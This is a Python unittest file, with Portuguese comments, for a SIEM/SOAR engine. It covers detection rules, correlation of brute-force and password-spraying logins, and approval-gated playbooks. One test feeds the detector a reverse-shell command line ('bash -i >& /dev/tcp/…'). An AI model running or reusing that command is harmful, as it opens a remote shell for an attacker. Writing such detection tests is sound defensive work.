"""Testes do Agente Programação 2/3: regras, correlação, SOAR, conectores."""
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from siem_soar import Engine, Event, JsonlConnector, SyslogConnector  # noqa: E402
from siem_soar.connectors import BlocklistConnector, ConnectorError, WebhookConnector  # noqa: E402
from siem_soar.playbooks import Playbook, PlaybookExecutor, eval_when, render  # noqa: E402
from siem_soar.rules import Rule, eval_condition, load_rules, match_value  # noqa: E402

BASE = Path(__file__).resolve().parents[1]
T0 = datetime(2026, 12, 25, 21, 0, tzinfo=timezone.utc)


def ev(minutes=0, **fields):
    """Event sintético em T0 + `minutes`, com os campos dados."""
    event = Event.from_dict(fields)
    event.timestamp = T0 + timedelta(minutes=minutes)
    return event


def falha(minutes=0, user="alice", ip="203.0.113.10"):
    """Evento de falha de logon (base p/ brute force/spraying)."""
    return ev(minutes, **{"event.action": "logon", "event.outcome": "failure",
                          "user.name": user, "source.ip": ip, "host.name": "srv-01"})


class TestRegras(unittest.TestCase):
    """Modificadores, condições (1/all of, not) e regra YAML com filtro."""
    def test_modificadores(self):
        self.assertTrue(match_value("Alice.Silva", "alice*", None))
        self.assertTrue(match_value("powershell.exe", "power", "startswith"))
        self.assertTrue(match_value("cmd /c whoami", "whoami", "contains"))
        self.assertTrue(match_value("10.1.2.3", "10.0.0.0/8", "cidr"))
        self.assertFalse(match_value("8.8.8.8", "10.0.0.0/8", "cidr"))
        self.assertTrue(match_value(3389, [22, 3389], "in"))
        self.assertTrue(match_value(7, 5, "gte"))
        self.assertTrue(match_value(None, False, "exists"))
        self.assertTrue(match_value("a1b", r"\d", "re"))

    def test_condicao(self):
        r = {"sel_a": True, "sel_b": False, "filter": False}
        self.assertTrue(eval_condition("1 of sel_* and not filter", r))
        self.assertFalse(eval_condition("all of sel_*", r))
        self.assertTrue(eval_condition("(sel_a or sel_b) and not filter", r))
        with self.assertRaises(Exception):
            eval_condition("inexistente", r)

    def test_regra_yaml_e_filtro(self):
        rules = {r.id: r for r in load_rules([BASE / "regras"])}
        self.assertIn("corr-bruteforce-001", rules)
        self.assertTrue(rules["auth-falha-001"].match(falha()))
        self.assertFalse(rules["auth-falha-001"].match(falha(user="svc_backup$")))
        shell = ev(**{"process.command_line": "bash -i >& /dev/tcp/1.2.3.4/4444"})
        self.assertTrue(rules["proc-shell-reversa-001"].match(shell))
        # aliases: src_ip/user casam com source.ip/user.name
        legado = Event.from_dict({"action": "logon", "outcome": "failure",
                                  "user": "bob", "src_ip": "1.2.3.4"})
        self.assertTrue(rules["auth-falha-001"].match(legado))


class TestCorrelacaoESoar(unittest.TestCase):
    """Correlação (janela, distintos, temporal) e pausa p/ aprovação do SOAR."""
    def setUp(self):
        """Cria engine isolada em diretório temporário."""
        self.tmp = tempfile.TemporaryDirectory()
        self.engine = Engine.from_paths(BASE / "regras", BASE / "playbooks",
                                        dry_run=True, base_dir=self.tmp.name)

    def tearDown(self):
        """Remove o diretório temporário do teste."""
        self.tmp.cleanup()

    def test_bruteforce_dispara_e_pausa_aprovacao(self):
        alerts, executions = [], []
        for i in range(5):
            result = self.engine.process(falha(minutes=i))
            alerts += result["alerts"]
            executions += result["executions"]
        corr = [a for a in alerts if a["rule_id"] == "corr-bruteforce-001"]
        self.assertEqual(len(corr), 1)
        self.assertEqual(corr[0]["context"]["count"], 5)
        self.assertEqual(corr[0]["group_key"], {"user.name": "alice", "source.ip": "203.0.113.10"})
        pb = [e for e in executions if e["playbook_id"] == "pb-resposta-bruteforce"]
        self.assertEqual(pb[0]["status"], "paused_approval")
        passos = {s["id"]: s["status"] for s in pb[0]["steps"]}
        self.assertEqual(passos["bloquear-ip"], "awaiting_approval")
        self.assertEqual(passos["abrir-ticket"], "ok")

    def test_janela_expira_sem_disparar(self):
        alerts = []
        for i in range(5):  # 1 falha a cada 3 min: nunca 5 em 5 min
            alerts += self.engine.process(falha(minutes=i * 3))["alerts"]
        self.assertFalse([a for a in alerts if a["rule_id"] == "corr-bruteforce-001"])

    def test_password_spraying_valores_distintos(self):
        alerts = []
        for i, user in enumerate(["a", "b", "c", "d"]):
            alerts += self.engine.process(falha(minutes=i, user=user))["alerts"]
        self.assertTrue([a for a in alerts if a["rule_id"] == "corr-password-spray-001"])

    def test_temporal_falha_depois_sucesso(self):
        self.engine.process(falha())
        sucesso = ev(2, **{"event.action": "logon", "event.outcome": "success",
                           "user.name": "alice", "source.ip": "203.0.113.10",
                           "host.name": "srv-01"})
        alerts = self.engine.process(sucesso)["alerts"]
        self.assertTrue([a for a in alerts if a["rule_id"] == "corr-falha-depois-sucesso-001"])

    def test_aprovacao_libera_bloqueio_dry_run(self):
        alerts, executions = [], []
        for i in range(5):
            result = self.engine.process(falha(minutes=i), approved_steps=["bloquear-ip"])
            alerts += result["alerts"]
            executions += result["executions"]
        pb = [e for e in executions if e["playbook_id"] == "pb-resposta-bruteforce"][0]
        self.assertEqual(pb["status"], "completed")
        bloqueio = [s for s in pb["steps"] if s["id"] == "bloquear-ip"][0]
        self.assertEqual(bloqueio["result"]["status"], "dry_run")


class TestConectoresEPlaybook(unittest.TestCase):
    """Conectores syslog/JSONL/blocklist/webhook e template/when sem eval."""
    def test_syslog_ssh(self):
        events = list(SyslogConnector().read(BASE / "exemplos" / "syslog.log"))
        self.assertEqual(events[0].get("user.name"), "alice")
        self.assertEqual(events[0].get("event.outcome"), "failure")
        self.assertEqual(events[1].get("user.name"), "admin")
        self.assertEqual(events[2].get("event.outcome"), "success")

    def test_jsonl_exemplo_completo(self):
        with tempfile.TemporaryDirectory() as tmp:
            engine = Engine.from_paths(BASE / "regras", BASE / "playbooks",
                                       dry_run=True, base_dir=tmp)
            alerts = []
            for event in JsonlConnector().read(BASE / "exemplos" / "eventos.jsonl"):
                alerts += engine.process(event)["alerts"]
            ids = {a["rule_id"] for a in alerts}
            self.assertTrue({"corr-bruteforce-001", "corr-falha-depois-sucesso-001",
                             "proc-shell-reversa-001"} <= ids)

    def test_blocklist_recusa_ip_privado(self):
        with self.assertRaises(ConnectorError):
            BlocklistConnector(dry_run=True).run({"ip": "192.168.1.10"})

    def test_webhook_exige_https_fora_do_dry_run(self):
        with self.assertRaises(ConnectorError):
            WebhookConnector(dry_run=False).run({"url": "http://exemplo.com/hook"})

    def test_template_e_when_sem_eval(self):
        ctx = {"alert": {"severity": "high", "context": {"source.ip": "1.2.3.4"}}}
        self.assertEqual(render("ip={{ alert.context.source.ip }}", ctx), "ip=1.2.3.4")
        self.assertTrue(eval_when("alert.severity in [high, critical]", ctx))
        self.assertFalse(eval_when("alert.severity == low", ctx))

    def test_acao_desconhecida_falha_com_trilha(self):
        pb = Playbook.from_dict({"id": "x", "steps": [{"id": "s", "action": "nada.aqui"}]})
        from siem_soar import Alert
        execution = PlaybookExecutor({}).run(pb, Alert("r", "t", "high", []))
        self.assertEqual(execution.status, "failed")
        self.assertIn("sem conector", execution.steps[0]["error"])


if __name__ == "__main__":
    unittest.main()
